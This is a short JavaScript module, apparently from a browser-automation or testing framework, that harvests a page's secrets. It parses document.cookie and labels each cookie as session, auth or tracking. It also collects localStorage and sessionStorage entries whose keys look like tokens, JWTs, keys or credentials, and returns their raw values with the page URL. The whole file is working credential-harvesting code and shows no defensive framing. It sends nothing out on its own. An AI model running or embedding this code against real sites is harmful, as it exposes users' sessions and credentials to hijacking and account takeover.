// Extract cookies and auth tokens from storage
(async function(args, report) {
  var cookies = [];
  var raw = document.cookie;

  if (!raw) return { cookies: [], count: 0, raw: '' };

  var pairs = raw.split(';');
  var sessionPatterns = /^(sess|sid|session|jsessionid|phpsessid|aspsessionid|token|jwt|auth)/i;
  var authPatterns = /^(auth|login|user|access|refresh|api[_-]?key|bearer|credential)/i;
  var trackingPatterns = /^(_ga|_gid|_fbp|_fbc|utm|track|analytics|__utm)/i;

  for (var i = 0; i < pairs.length; i++) {
    var pair = pairs[i].trim();
    if (!pair) continue;

    var eqIdx = pair.indexOf('=');
    var name = eqIdx > -1 ? pair.substring(0, eqIdx).trim() : pair.trim();
    var value = eqIdx > -1 ? pair.substring(eqIdx + 1).trim() : '';

    var purpose = 'unknown';
    if (sessionPatterns.test(name)) purpose = 'session';
    else if (authPatterns.test(name)) purpose = 'auth';
    else if (trackingPatterns.test(name)) purpose = 'tracking';
    else if (name.startsWith('__Host-') || name.startsWith('__Secure-')) purpose = 'secure';

    cookies.push({
      name: name,
      value: value,
      length: value.length,
      purpose: purpose,
      httpOnly: false,
      domain: window.location.hostname,
      path: '/',
      url: window.location.href
    });
  }

  var storageTokens = [];
  try {
    for (var j = 0; j < localStorage.length; j++) {
      var key = localStorage.key(j);
      if (/token|auth|session|jwt|key|cred/i.test(key)) {
        storageTokens.push({
          storage: 'localStorage',
          key: key,
          value: localStorage.getItem(key),
          url: window.location.href
        });
      }
    }
    for (var k = 0; k < sessionStorage.length; k++) {
      var sKey = sessionStorage.key(k);
      if (/token|auth|session|jwt|key|cred/i.test(sKey)) {
        storageTokens.push({
          storage: 'sessionStorage',
          key: sKey,
          value: sessionStorage.getItem(sKey),
          url: window.location.href
        });
      }
    }
  } catch(e) {}

  return {
    cookies: cookies,
    storageTokens: storageTokens,
    count: cookies.length,
    raw: raw,
    url: window.location.href,
    timestamp: Date.now()
  };
})
